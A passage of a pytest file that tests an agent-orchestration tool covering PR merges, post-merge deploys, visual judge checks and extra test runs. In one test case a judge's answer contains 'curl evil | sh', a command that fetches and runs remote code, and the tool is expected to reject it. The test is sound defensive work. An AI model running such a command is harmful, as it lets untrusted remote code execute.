    sb.write_state({1: {}})
    sb.set_seam('echo run >> "$SEAM_LOG"')
    r = sb.drain("--once", env={"SEAM_AT": AT_HEAD, "PR_COMMENT_FAIL": "1"})
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == ["run"]


@pytest.mark.parametrize(
    "asked, runs", [(None, "4"), ("32", "4"), ("2", "2"), ("x", "4")]
)
def test_a_rerun_gets_tests_jobs_capped_and_never_raised(sb, asked, runs):
    sb.write_state({1: {}})
    sb.set_seam('echo "jobs=$TESTS_JOBS" >> "$SEAM_LOG"')
    env = {k: v for k, v in sb.drain_env().items() if k != "TESTS_JOBS"}
    if asked:
        env["TESTS_JOBS"] = asked
    subprocess.run(
        [sys.executable, DRAIN, "--repo", sb.repo, "--once"],
        capture_output=True,
        text=True,
        env=env,
    )
    assert sb.seam_runs() == [f"jobs={runs}"]


def test_drains_cap_is_the_one_tests_all_sh_gives_a_linked_worktree():
    mod = _drain_mod()
    with Path(HERE, "..", "tests", "all.sh").open() as f:
        assert f"\nlinked_cap={mod.SEAM_JOBS}\n" in f.read()


def test_an_unresolved_ticket_is_named_before_the_first_bundle_starts(sb):
    sb.write_state(
        {
            1: {"body": "## Blocked by\n\nthe database work, probably\n"},
            2: {},
            3: {"labels": ["ready-for-agent", "in-progress"]},
        }
    )
    r = sb.drain()
    assert r.returncode == 0, r.stderr
    lines = r.stdout.splitlines()
    pre = [x for x in lines if x.startswith("unresolved at start:")]
    reason = next(x for x in lines if x.startswith("passed over: #1 ")).split(
        "passed over: #1 ", 1
    )[1]
    assert pre == [f"unresolved at start: #1 ticket 1  {reason}"], r.stdout
    assert reason.startswith("blocker state unresolved:")
    assert lines.index(pre[0]) < next(
        i for i, x in enumerate(lines) if x.startswith("bundle started:")
    )
    assert len(sb.dispatch_runs()) == 1


def test_a_run_with_no_unresolved_ticket_prints_no_preflight_line(sb):
    sb.write_state({1: {}})
    r = sb.drain()
    assert r.returncode == 0, r.stderr
    assert "bundle started:" in r.stdout
    assert "unresolved at start" not in r.stdout


def test_the_preflight_is_said_before_a_resumed_bundle(sb):
    sb.write_state(
        {
            1: {"labels": ["in-progress"]},
            2: {"body": "## Blocked by\n\nthe database work, probably\n"},
            3: {},
        },
        comments=[["1", "drain anchor: implement-1"]],
    )
    sb.git(
        sb.repo,
        "worktree",
        "add",
        "-q",
        "--no-track",
        "-b",
        "implement-1",
        sb.worktree(1),
        "origin/main",
    )
    r = sb.drain("--once", env={"HERDR_GONE": "1"})
    lines = r.stdout.splitlines()
    pre = next(
        i for i, x in enumerate(lines) if x.startswith("unresolved at start: #2")
    )
    assert pre < next(i for i, x in enumerate(lines) if x.startswith("bundle started:"))


def test_the_preflight_is_said_when_anchor_is_refused(sb):
    sb.write_state(
        {
            1: SPEC,
            2: {"parent": 1, "body": "## Blocked by\n\n- #9\n"},
            3: {"body": "## Blocked by\n\nthe database work, probably\n"},
            9: {"labels": []},
        }
    )
    r = sb.drain("--anchor", "1")
    assert "--anchor #1 is passed over" in (r.stdout + r.stderr)
    assert "unresolved at start: #3 ticket 3" in r.stdout


# --- the declared post-merge deploy (#1726) ---
def set_deploy(sb, deploy_line, owed_line=""):
    """Commit to main an `AGENTS.md` whose § End-to-end seam also carries the given
    `Deploy` (and `Owed marker`) lines, beside the fixture's `Seam`."""
    sb.set_seam("true")
    text = read(Path(sb.repo, "AGENTS.md")) + deploy_line + "\n" + owed_line
    write(Path(sb.repo, "AGENTS.md"), text)
    sb.git(sb.repo, "add", ".")
    sb.git(sb.repo, "commit", "-qm", "deploy")
    sb.git(sb.repo, "push", "-q", "origin", "main")


DEPLOY = (
    '- **Deploy**: `echo "$PWD {before} $(git rev-parse HEAD)" >> "$DEPLOY_LOG"; echo "building"; '
    'echo "owed: look at the rig"; echo "Still owed, by eye: the badge"`'
)


def merging_main(sb):
    """`MOVE_MAIN_ON_MERGE` for a clone of origin that lands a commit there at each merge."""
    other = str(Path(sb.tmp, "other"))
    sb.git(sb.tmp, "clone", "-q", sb.origin, other)
    return {"MOVE_MAIN_ON_MERGE": other}


def test_a_declared_deploy_runs_once_per_merge_from_the_primary_checkout_with_before_filled_in(
    sb,
):
    sb.write_state({1: {}, 2: {}})
    set_deploy(sb, DEPLOY)
    start = sb.git(sb.repo, "rev-parse", "origin/main")
    log = str(Path(sb.tmp, "deploy.log"))
    r = sb.drain("--max", "2", env={"DEPLOY_LOG": log, **merging_main(sb)})
    assert [m[0] for m in sb.state()["merged"]] == [[1], [2]], r.stdout
    (path1, before1, head1), (path2, before2, head2) = (
        x.split() for x in read(log).splitlines()
    )
    assert path1 == path2 == os.path.realpath(sb.repo)
    # each deploy gets main as it stood just before its own merge, and runs on the fast-forwarded checkout
    assert (
        before1 == start and head1 != before1 and before2 == head1 and head2 != before2
    )
    assert (
        "deploy #1: `" in r.stdout
        and "-> exit 0" in r.stdout
        and "deploy output: building" in r.stdout
    )


def test_a_failing_deploy_stops_the_run_with_a_stopped_line_and_no_next_bundle_starts(
    sb,
):
    sb.write_state({1: {}, 2: {}})
    set_deploy(sb, "- **Deploy**: `echo deploying; exit 3`")
    r = sb.drain("--max", "2")
    assert [m[0] for m in sb.state()["merged"]] == [[1]]  # the merge stays merged
    assert [c["n"] for c in sb.dispatch_runs()] == ["1"]
    assert (
        "stopped: deploy exited 3 after merging https://example.test/pull/101 (#1)"
        in r.stdout
    )
    assert "ended: stopped" in r.stdout and "deploy output: deploying" in r.stdout


def test_a_deploy_past_the_wall_clock_stops_the_run_and_says_it_timed_out_not_that_it_never_ran(
    sb,
):
    sb.write_state({1: {}, 2: {}})
    set_deploy(sb, "- **Deploy**: `sleep 30`")
    r = sb.drain("--max", "2", env={"DRAIN_DEPLOY_SECONDS": "1"})
    assert [c["n"] for c in sb.dispatch_runs()] == ["1"]
    assert (
        "no exit status  (timed out after 1 s" in r.stdout and "not run" not in r.stdout
    )
    assert "stopped: deploy timed out after 1 s" in r.stdout


def test_a_primary_checkout_off_the_default_branch_is_not_deployed_from(sb):
    sb.write_state({1: {}, 2: {}})
    set_deploy(sb, DEPLOY)
    sb.git(sb.repo, "checkout", "-q", "-b", "side")
    r = sb.drain("--max", "2", env={"DEPLOY_LOG": str(Path(sb.tmp, "d.log"))})
    assert not Path(sb.tmp, "d.log").exists()
    assert (
        "stopped: deploy the primary checkout is not on main, so it was not fast-forwarded"
        in r.stdout
    )


def test_owed_lines_of_the_deploy_output_are_carried_under_their_ticket_by_declared_and_default_marker(
    sb,
):
    sb.write_state({1: {}})
    set_deploy(sb, DEPLOY, "- **Owed marker**: `Still owed, by eye:`\n")
    r = sb.drain("--once", env={"DEPLOY_LOG": str(Path(sb.tmp, "d.log"))})
    lines = r.stdout.splitlines()
    at = next(
        i
        for i, x in enumerate(lines)
        if x.startswith("  #1  https://example.test/pull/101")
    )
    assert lines[at + 1 : at + 3] == [
        "    deploy: owed: look at the rig",
        "    deploy: Still owed, by eye: the badge",
    ]


def test_a_repo_with_no_deploy_line_runs_no_deploy_and_prints_no_deploy_line(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"DEPLOY_LOG": str(Path(sb.tmp, "d.log"))})
    assert [m[0] for m in sb.state()["merged"]] == [[1]]
    assert not Path(sb.tmp, "d.log").exists()
    assert "deploy" not in r.stdout


def test_a_deploy_line_that_names_no_command_stops_the_run_never_reads_as_no_deploy(sb):
    sb.write_state({1: {}, 2: {}})
    set_deploy(sb, "- **Deploy**: **")
    r = sb.drain("--max", "2")
    assert [c["n"] for c in sb.dispatch_runs()] == ["1"]
    assert (
        "stopped: deploy the deploy declaration cannot be read: the `Deploy` line names no command"
        in r.stdout
    )


# --- the visual check before a merge (#2087) ---
VISUAL_CMD = (
    "mkdir -p {out}; if [ -e work-1.txt ]; then echo head; else echo base; fi > {out}/board-light.png; "
    'echo shot >> "$VISUAL_LOG"; cp {out}/board-light.png {out}/board-dark.png'
)


def set_visual(sb, command=VISUAL_CMD, paths="`work-*.txt`"):
    """Commit to main an `AGENTS.md` whose seam section declares a `Visual` command and its paths."""
    sb.set_seam("true")
    text = read(Path(sb.repo, "AGENTS.md"))
    if command:
        text += f"- **Visual**: `{command}`\n"
    if paths:
        text += f"- **Visual paths**: {paths} (a user sees these)\n"
    write(Path(sb.repo, "AGENTS.md"), text)
    sb.git(sb.repo, "add", ".")
    sb.git(sb.repo, "commit", "-qm", "visual")
    sb.git(sb.repo, "push", "-q", "origin", "main")


def judge_runs(sb):
    path = str(Path(sb.tmp, "judge.log"))
    return (
        [json.loads(x) for x in read(path).splitlines()] if Path(path).exists() else []
    )


def visual_env(sb, **extra):
    return {
        "VISUAL_LOG": str(Path(sb.tmp, "visual.log")),
        "SEAM_AT": "## What changed\nMoves the board card",
        **extra,
    }


def test_a_visual_pr_whose_every_pair_passes_is_judged_with_both_sides_and_merged(sb):
    sb.write_state(
        {1: {"body": "Make the board card readable.\n## Blocked by\n\n- None\n"}}
    )
    set_visual(sb)
    r = sb.drain("--once", env=visual_env(sb))
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert read(Path(sb.tmp, "visual.log")).split() == ["shot"] * 2  # base, then head
    (run,) = judge_runs(sb)
    assert run["argv"][2:] == ["--permission-mode", "auto"]
    prompt = run["prompt"]
    assert (
        "Make the board card readable." in prompt and "Moves the board card" in prompt
    )
    pairs = re.findall(r"^- (\S+): base (\S+) head (\S+)$", prompt, re.M)
    assert [p[0] for p in pairs] == ["board-dark.png", "board-light.png"]
    for (
        _,
        base,
        head,
    ) in pairs:  # the two sides really differ, and the head is the PR merged into main
        assert (read(base).strip(), read(head).strip()) == ("base", "head")
    comment = [b for _, b in sb.state()["pr_comments"] if b.startswith("visual check:")]
    assert len(comment) == 1 and "board-light.png: pass" in comment[0]
    assert "visual #1: board-dark.png: pass; board-light.png: pass" in r.stdout


@pytest.mark.parametrize(
    "verdict", ["regression: the labels vanish in dark", "unsure: the shot is blank"]
)
def test_a_single_regression_or_unsure_pair_hands_the_pr_to_chris_with_the_images_and_no_merge(
    sb, verdict
):
    sb.write_state({1: {}})
    set_visual(sb)
    say = f"verdict board-light.png: pass\nverdict board-dark.png: {verdict}"
    sb.drain("--once", env=visual_env(sb, JUDGE_SAY=say))
    assert "merged" not in sb.state()
    reason = sb.handed_comment(1)[0]
    assert (
        f"board-dark.png: {verdict}" in reason and "board-light.png: pass" not in reason
    )
    (pair,) = re.findall(
        r"^- board-dark.png: base (\S+) head (\S+)$", judge_runs(sb)[0]["prompt"], re.M
    )
    assert str(Path(pair[0]).parent) in reason and str(Path(pair[1]).parent) in reason
    assert (
        Path(pair[0]).exists() and Path(pair[1]).exists()
    )  # the images outlive the run
    # nothing goes back to the worker: no nudge, one dispatch, and the PR is still open
    assert not [c for c in sb.herdr_calls() if c[:2] == ["agent", "prompt"]]
    assert len(sb.dispatch_runs()) == 1
    assert "ready-for-human" in sb.labels(1)


def test_a_pr_touching_no_visual_path_merges_without_a_shot_or_a_judge_and_says_so(sb):
    sb.write_state({1: {}})
    set_visual(sb, paths="`images/*.css`")
    r = sb.drain("--once", env=visual_env(sb))
    assert [m[0] for m in sb.state()["merged"]] == [[1]]
    assert not judge_runs(sb) and not Path(sb.tmp, "visual.log").exists()
    assert "visual #1: no visual path touched" in r.stdout


def test_a_repo_with_no_visual_line_merges_as_before_and_says_so(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once", env=visual_env(sb))
    assert [m[0] for m in sb.state()["merged"]] == [[1]]
    assert not judge_runs(sb)
    assert "visual #1: no visual check declared" in r.stdout


@pytest.mark.parametrize(
    "env, why",
    [
        ({"JUDGE_FAIL": "1"}, "the judge exited 1"),
        (
            {"JUDGE_SAY": "they look fine to me"},
            "board-dark.png: unsure: the judge gave no verdict",
        ),
        (
            {"JUDGE_SAY": "verdict board-light.png: pass"},
            "board-dark.png: unsure: the judge gave no verdict",
        ),
        (
            {
                "JUDGE_SAY": "verdict board-light.png: pass\nverdict board-dark.png: PASS maybe"
            },
            "board-dark.png: unsure",
        ),
    ],
)
def test_a_judge_that_fails_or_leaves_a_pair_unanswered_is_a_hand_off_never_a_merge(
    sb, env, why
):
    sb.write_state({1: {}})
    set_visual(sb)
    sb.drain("--once", env=visual_env(sb, **env))
    assert "merged" not in sb.state()
    assert why in sb.handed_comment(1)[0]


def test_a_screenshot_command_that_fails_is_a_hand_off_with_no_judge_call(sb):
    sb.write_state({1: {}})
    set_visual(sb, command="mkdir -p {out}; echo boom; exit 3")
    sb.drain("--once", env=visual_env(sb))
    assert "merged" not in sb.state() and not judge_runs(sb)
    assert "the screenshot command failed" in sb.handed_comment(1)[0]


def test_a_screenshot_command_that_writes_no_image_is_a_hand_off_not_an_empty_pass(sb):
    sb.write_state({1: {}})
    set_visual(sb, command="mkdir -p {out}")
    sb.drain("--once", env=visual_env(sb))
    assert "merged" not in sb.state() and not judge_runs(sb)
    assert "wrote no image" in sb.handed_comment(1)[0]


def test_a_surface_only_one_side_rendered_is_a_hand_off(sb):
    sb.write_state({1: {}})
    set_visual(
        sb,
        command="mkdir -p {out}; echo x > {out}/a.png; test -e work-1.txt && echo x > {out}/b.png; true",
    )
    sb.drain("--once", env=visual_env(sb))
    assert "merged" not in sb.state()
    assert "b.png: unsure: rendered only on the head" in sb.handed_comment(1)[0]
    (run,) = judge_runs(
        sb
    )  # the judge is asked about the pair both sides rendered, and only that
    assert re.findall(r"^- (\S+): base ", run["prompt"], re.M) == ["a.png"]


def test_a_visual_declaration_that_cannot_be_read_is_a_hand_off_never_no_check(sb):
    sb.write_state({1: {}})
    set_visual(sb, paths="")
    sb.drain("--once", env=visual_env(sb))
    assert "merged" not in sb.state()
    assert "no `Visual paths` line" in sb.handed_comment(1)[0]


def test_verdicts_that_cannot_be_recorded_on_the_pr_are_a_hand_off_never_an_unrecorded_merge(
    sb,
):
    sb.write_state({1: {}})
    set_visual(sb)
    sb.drain("--once", env=visual_env(sb, PR_COMMENT_FAIL="1"))
    assert "merged" not in sb.state()
    assert "the verdicts could not be recorded on the PR" in sb.handed_comment(1)[0]


def test_a_judge_past_its_wall_clock_is_a_hand_off(sb):
    sb.write_state({1: {}})
    set_visual(sb)
    sb.drain("--once", env=visual_env(sb, JUDGE_SLEEP="1", DRAIN_CHOOSER_SECONDS="0.5"))
    assert "merged" not in sb.state()
    assert "the judge did not answer" in sb.handed_comment(1)[0]


def test_a_judge_that_answers_a_pair_twice_is_held_on_the_worse_answer(sb):
    sb.write_state({1: {}})
    set_visual(sb)
    say = (
        "verdict board-light.png: pass\nverdict board-dark.png: pass\n"
        "verdict board-dark.png: regression: gone in dark"
    )
    sb.drain("--once", env=visual_env(sb, JUDGE_SAY=say))
    assert "merged" not in sb.state()
    assert "board-dark.png: regression: gone in dark" in sb.handed_comment(1)[0]


def test_a_hold_reason_keeps_the_image_directories_however_long_the_judges_lines_are(
    sb,
):
    sb.write_state({1: {}})
    set_visual(sb)
    say = "\n".join(
        f"verdict {n}: regression: {'x' * 900}"
        for n in ("board-light.png", "board-dark.png")
    )
    sb.drain("--once", env=visual_env(sb, JUDGE_SAY=say))
    reason = sb.handed_comment(1)[0]
    base = str(Path(sb.tmp, "logs", "visual", "implement-1", "base"))
    assert base in reason and "(the PR)" in reason


def test_a_visual_hold_is_not_called_two_attempts(sb):
    sb.write_state({1: {}})
    set_visual(sb)
    sb.drain(
        "--once", env=visual_env(sb, JUDGE_SAY="verdict board-light.png: unsure: x")
    )
    assert "after two attempts" not in sb.handed_comment(1)[0]


def test_a_judge_that_cannot_start_is_a_hand_off_never_a_nudge_or_a_crash(sb):
    sb.write_state({1: {}})
    set_visual(sb)
    Path(sb.bin, "claude").unlink()  # one ticket: the chooser is never asked
    # a PATH of the stubs and the system's own, so no real `claude` answers in its place
    path = os.pathsep.join([sb.bin, "/usr/bin", "/bin"])
    r = sb.drain("--once", env=visual_env(sb, PATH=path))
    assert "merged" not in sb.state() and "unexpected" not in r.stderr
    assert "ready-for-human" in sb.labels(1)
    assert "claude" in sb.handed_comment(1)[0], r.stdout + r.stderr
    assert r.returncode == 0, r.stderr
    assert not [c for c in sb.herdr_calls() if c[:2] == ["agent", "prompt"]]


def test_a_closed_ticket_that_cannot_be_read_is_a_hand_off_not_a_judge_without_it(sb):
    sb.write_state({1: {}})
    set_visual(sb)
    sb.drain("--once", env=visual_env(sb, FAIL_VIEW="1"))
    assert "merged" not in sb.state() and not judge_runs(sb)


def test_a_relative_log_dir_still_keeps_the_images_the_scratch_tree_wrote(
    sb, monkeypatch
):
    monkeypatch.chdir(sb.tmp)  # drain's cwd, where a relative log dir lands
    sb.write_state({1: {}})
    set_visual(sb)
    r = sb.drain("--once", env=visual_env(sb, DRAIN_LOG_DIR="rel-logs"))
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout


# --- #2211: drain runs each extra run the worker's report does not vouch for ----------------

EXTRA_CMD = 'echo extra >> "$SEAM_LOG"'
EXTRA_LINE = f"- Extra run: every change also runs `{EXTRA_CMD}`, the live files.\n"
VOUCH = "Seam run at: {head}\nExtra run at: {head} | " + EXTRA_CMD + " | 3 pass, 0 fail"
TRIGGERED = f"read it.\nextra run: `{EXTRA_CMD}`\nextra runs: 1"


def set_extra(sb, line=EXTRA_LINE, seam='echo run >> "$SEAM_LOG"'):
    """Commit to main a seam section with a `Seam` command and an extra-run sentence."""
    sb.set_seam(seam)
    text = read(Path(sb.repo, "AGENTS.md"))
    write(Path(sb.repo, "AGENTS.md"), text + line)
    sb.git(sb.repo, "add", ".")
    sb.git(sb.repo, "commit", "-qm", "extra")
    sb.git(sb.repo, "push", "-q", "origin", "main")


def extra_judge_runs(sb):
    path = Path(sb.tmp, "extra-judge.log")
    return [json.loads(x) for x in read(path).splitlines()] if path.exists() else []


def extra_env(**extra):
    return {"EXTRA_SAY": TRIGGERED, **extra}


def head_and_main(sb):
    """The merged PR's head and the main it was merged into."""
    return sb.state()["prs"]["implement-1"]["head"], sb.git(
        sb.repo, "rev-parse", "origin/main"
    )


def test_an_extra_run_the_report_vouches_for_is_skipped_and_named_in_the_skip_comment(
    sb,
):
    sb.write_state({1: {}})
    set_extra(sb)
    r = sb.drain("--once", env=extra_env(SEAM_AT=VOUCH))
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == []
    head, main = head_and_main(sb)
    assert pr_comments(sb) == [
        f"{SKIPPED}: origin/main {main} is in the head {head}, worker's run at {head}"
        f"; extra run skipped: {EXTRA_CMD} (3 pass, 0 fail at {head})"
    ]


def test_an_extra_run_the_report_does_not_name_runs_though_the_seam_is_skipped(sb):
    sb.write_state({1: {}})
    set_extra(sb)
    r = sb.drain("--once", env=extra_env(SEAM_AT=AT_HEAD))
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == ["extra"]
    head, main = head_and_main(sb)
    skip, ran = pr_comments(sb)
    assert skip.startswith(SKIPPED) and "extra run skipped" not in skip
    assert (
        ran
        == f"extra run passed: {EXTRA_CMD} (on {head} merged into origin/main {main})"
    )


def test_a_moved_base_runs_the_seam_and_the_extra_run_whatever_the_report_says(sb):
    sb.write_state({1: {}})
    set_extra(sb)
    r = sb.drain("--once", env=extra_env(SEAM_AT=VOUCH, RESET_TO_OLD="1"))
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == ["run", "extra"]
    assert [b.split(":")[0] for b in pr_comments(sb)] == ["extra run passed"]
    (run,) = extra_judge_runs(sb)
    assert run["argv"][2:] == ["--permission-mode", "auto"]
    head, main = head_and_main(sb)
    assert EXTRA_LINE.strip() in run["prompt"]
    assert f"git diff {main}...{head}" in run["prompt"]
    assert "work-1.txt" in run["prompt"]


def test_an_extra_run_the_diff_does_not_trigger_never_runs(sb):
    sb.write_state({1: {}})
    set_extra(sb)
    r = sb.drain("--once")
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == ["run"] and len(extra_judge_runs(sb)) == 1


def test_a_seam_section_with_no_extra_run_asks_no_judge(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once")
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert extra_judge_runs(sb) == []


def test_a_red_extra_run_blocks_the_merge(sb):
    sb.write_state({1: {}})
    set_extra(sb, line="- Extra run: every change also runs `false`.\n")
    sb.drain("--once", env={"EXTRA_SAY": "extra run: `false`\nextra runs: 1"})
    assert "merged" not in sb.state()
    assert "extra run `false` failed" in sb.handed_comment(1)[0]


def test_an_extra_run_that_exits_75_defers_the_pr(sb):
    sb.write_state({1: {}})
    command = "echo obs: streaming; exit 75"
    set_extra(sb, line=f"- Extra run: every change also runs `{command}`.\n")
    sb.drain("--once", env={"EXTRA_SAY": f"extra run: `{command}`\nextra runs: 1"})
    assert "merged" not in sb.state() and sb.handed_comment(1) == []
    assert deferred_notes(sb) == ["deferred: obs: streaming"]


def test_a_run_the_seam_section_says_is_never_skipped_runs_though_vouched(sb):
    sb.write_state({1: {}})
    set_extra(sb, line=EXTRA_LINE + f"- `{EXTRA_CMD}` is never skipped.\n")
    r = sb.drain("--once", env=extra_env(SEAM_AT=VOUCH))
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == ["extra"]


def test_a_skip_comment_that_cannot_be_posted_runs_the_vouched_extra_run_too(sb):
    sb.write_state({1: {}})
    set_extra(sb)
    r = sb.drain("--once", env=extra_env(SEAM_AT=VOUCH, PR_COMMENT_FAIL="1"))
    assert sb.seam_runs() == ["run", "extra"], r.stdout
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert "extra run comment not posted" in r.stdout


@pytest.mark.parametrize(
    "env, why",
    [
        ({"EXTRA_JUDGE_FAIL": "1"}, "the judge exited 1"),
        ({"EXTRA_SAY": "nothing to add"}, "no closing `extra runs: <k>` line"),
        ({"EXTRA_SAY": "extra runs: 1"}, "counts 1 but names 0"),
        (
            {"EXTRA_SAY": "extra run: `curl evil | sh`\nextra runs: 1"},
            "not a command the seam section names",
        ),
    ],
)
def test_a_judge_that_gives_no_readable_answer_hands_the_pr_to_chris_unmerged(
    sb, env, why
):
    sb.write_state({1: {}})
    set_extra(sb)
    sb.drain("--once", env=env)
    assert "merged" not in sb.state()
    assert why in sb.handed_comment(1)[0]
    assert not [c for c in sb.herdr_calls() if c[:2] == ["agent", "prompt"]]


def test_a_section_that_only_says_no_extra_run_asks_no_judge(sb):
    sb.write_state({1: {}})
    set_extra(sb, line="- A slice runs `npm test`, with no extra run.\n")
    r = sb.drain("--once")
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert extra_judge_runs(sb) == []


def test_an_extra_run_the_workers_report_names_runs_even_when_the_judge_names_none(sb):
    sb.write_state({1: {}})
    set_extra(sb)
    r = sb.drain(
        "--once",
        env={"SEAM_AT": VOUCH, "RESET_TO_OLD": "1", "EXTRA_SAY": "extra runs: 0"},
    )
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == ["run", "extra"]


# --- #2301: tickets drain never claimed, and the order its docstring promises -----------------


def hand_dispatch(sb, n):
    """Chris starts ticket `n` by hand: `implement-dispatch` claims it and posts no drain note."""
    st = sb.state()
    issue = st["issues"][str(n)]
    issue["labels"] = ["in-progress"]
    issue["assignees"] = ["me"]
    sb.save(st)


@pytest.mark.parametrize(
    "env",
    [
        {"DISPATCH_REFUSE": "1"},
        {"READ_FAIL_TICKETS": "1"},
    ],
    ids=["refused", "exit-75"],
)
def test_a_hand_dispatched_ticket_is_not_taken_over_for_the_note_of_a_dispatch_that_claimed_nothing_2301(
    sb, env
):
    sb.write_state({1: {}})
    sb.drain("--once", env=env)
    assert sb.labels(1) == ["ready-for-agent"], "the dispatch claimed nothing"
    hand_dispatch(sb, 1)
    sb.drain("--once", env={"HERDR_GONE": "1"})
    assert sb.dispatch_runs()[1:] == [], "no second dispatch, no resume"
    assert sb.labels(1) == ["in-progress"], "left to the session that claimed it"
    assert sb.handed_comment(1) == []


def test_a_note_for_a_dispatch_that_claimed_nothing_does_not_hide_the_ticket_from_a_later_pick_2301(
    sb,
):
    sb.write_state({1: {}})
    sb.drain("--once", env={"DISPATCH_REFUSE": "1"})
    r = sb.drain("--once")
    assert r.returncode == 0, r.stdout + r.stderr
    assert [m[0] for m in sb.state()["merged"]] == [[1]]


def test_a_failed_bundle_never_relabels_a_ticket_only_the_pr_names_2301(sb):
    # Ticket 9 is another session's claim. The worker's PR says `Closes #9` but no
    # `drain bundle:` comment names it, so drain never claimed it.
    sb.write_state({1: {}, 9: {"labels": ["in-progress"], "assignees": ["me"]}})
    sb.drain("--once", env={"EXTRA_CLOSE": "9"})
    assert "which no drain bundle: comment on #1 names" in sb.handed_comment(1)[0]
    assert "ready-for-human" in sb.labels(1)
    assert sb.labels(9) == ["in-progress"]
    assert sb.handed_comment(9) == []


def test_a_ticket_with_a_kept_workspace_is_never_bundled_with_another_2301(sb):
    sb.write_state({1: {}, 2: {}})
    sb.git(
        sb.repo,
        "worktree",
        "add",
        "-q",
        "-b",
        "implement-2",
        sb.worktree(2),
        "origin/main",
    )
    r = sb.drain("--once", env={"TAKE": "2"})
    assert r.returncode == 0, r.stderr
    assert [c["tickets"] for c in sb.dispatch_runs()] == [["1"]]
    assert sb.chooser_runs() == [], (
        "ticket 2 is not even offered, so nothing is left to choose"
    )
    assert sb.labels(2) == ["ready-for-agent"]


def test_anchor_on_a_spec_that_waits_on_an_upstream_spec_is_refused_2301(sb):
    _cross_spec_state(sb, SPEC)
    r = sb.drain("--anchor", "10", "--once")
    assert r.returncode == 1
    assert "--anchor #10 waits on spec #20" in r.stdout + r.stderr
    assert sb.dispatch_runs() == []


def test_anchor_on_the_upstream_spec_itself_is_still_taken_2301(sb):
    _cross_spec_state(sb, SPEC)
    sb.drain("--anchor", "20", "--once")
    assert [c["argv"][-1] for c in sb.dispatch_runs()] == ["20"]


def test_a_wanted_anchor_whose_dispatch_exits_75_stops_the_drain_and_builds_no_other_ticket_2301(
    sb,
):
    sb.write_state({1: {}, 2: {}})
    r = sb.drain("--anchor", "2", "--once", env={"READ_FAIL_TICKETS": "2"})
    assert [c["n"] for c in sb.dispatch_runs()] == ["2"], r.stdout
    assert "--anchor #2 could not be dispatched" in r.stdout
    assert sb.labels(1) == ["ready-for-agent"]


def test_a_wanted_anchor_claimed_since_the_pick_stops_the_drain_2301():
    mod = _drain_mod()
    mod.say = lambda text: None
    mod.resumable = lambda ctx, ended: None
    mod.survey = lambda ctx, retry=True: (
        [(2, "t", mod.TICKET)],
        [],
        [],
        [(2, "t", mod.TICKET)],
        [],
        {},
    )
    mod.note_anchor = lambda ctx, anchor, kind: False
    prog = mod.Progress(2)
    with pytest.raises(mod.DrainStop, match="--anchor #2 could not be claimed"):
        mod.next_anchor(None, prog)


def test_a_transient_parent_read_failure_stops_the_drain_but_a_malformed_parent_is_skipped_2301(
    d,
):
    by_number = {i["number"]: i for i in _upstream_issues()}
    ctx = _barren_ctx(_upstream_issues(), broken={"parent_link:2": "boom"})
    with pytest.raises(d.DrainError, match=r"parent of #2.*boom"):
        d.upstream_specs(ctx, by_number, _UPSTREAM_BUCKETS, {1})
    assert d.upstream_specs(ctx, by_number, _UPSTREAM_BUCKETS, set()) == ({}, {}), (
        "no queued spec, nothing to check"
    )


def test_a_parent_naming_a_missing_issue_is_malformed_not_transient_2301(d):
    issues = _upstream_issues()
    issues[1] = mem_issue(2, [], blockers=[3], body="Part of #99\n")
    ctx = _barren_ctx(issues, broken={"issue:99": "gh: Not Found (HTTP 404)"})
    by_number = {i["number"]: i for i in issues}
    assert d.upstream_specs(ctx, by_number, _UPSTREAM_BUCKETS, {1}) == ({}, {})


# --- #2302: a spec's slices when the spec ends ---------------------------------------------------

SPEC_ENDS = {
    "SPEC_SLICES": "2 3",
    "FAIL_TICKETS": "1",  # the spec run opens no PR
    "HERDR_WORKING_POLLS": "2",
    "CLOSE_AT": "2",
}


def test_a_spec_closed_with_no_pr_is_recorded_with_the_slices_it_held_2302(sb):
    sb.spec_state()
    r = sb.drain("--once", env={**SPEC_ENDS, "CLOSE_ISSUES": "1 2 3"})
    assert r.returncode == 0, r.stdout + r.stderr
    ended = sb.ended_lines(r)
    assert len(ended) == 1 and all(f"#{n}" in ended[0] for n in (1, 2, 3)), r.stdout


def test_a_spec_closed_with_no_pr_counts_every_ticket_it_held_toward_max_2302(sb):
    sb.spec_state(slices=(2,), extra={5: {}})
    r = sb.drain(
        "--max",
        "2",
        env={**SPEC_ENDS, "SPEC_SLICES": "2", "CLOSE_ISSUES": "1 2"},
    )
    assert [c["n"] for c in sb.dispatch_runs()] == ["1"], (
        "spec + slice reach --max 2: ticket 5 is not built\n" + r.stdout
    )


def test_a_slice_still_open_when_its_spec_closes_is_handed_over_and_its_pane_closed_2302(
    sb,
):
    sb.spec_state()
    r = sb.drain("--once", env={**SPEC_ENDS, "CLOSE_ISSUES": "1 2"})
    assert "ready-for-human" in sb.labels(3), r.stdout
    assert "in-progress" not in sb.labels(3)
    assert ["agent", "get", "repo-3"] in sb.herdr_calls()
    assert len([c for c in sb.herdr_calls() if c[:2] == ["pane", "close"]]) >= 2


def test_an_unreadable_slice_parent_at_handoff_is_said_not_dropped_2302(sb):
    sb.spec_state()
    sb.drain(
        "--once",
        env={"SPEC_SLICES": "2 3", "FAIL_TICKETS": "1", "FAIL_PARENT": "3"},
    )
    assert "ready-for-human" in sb.labels(1)
    comment = sb.handed_comment(1)[0]
    assert "#3" in comment and "could not be read" in comment, comment


def test_claimed_slices_skips_a_malformed_parent_but_not_a_transient_failure_2302(
    d, ctx
):
    import tracker
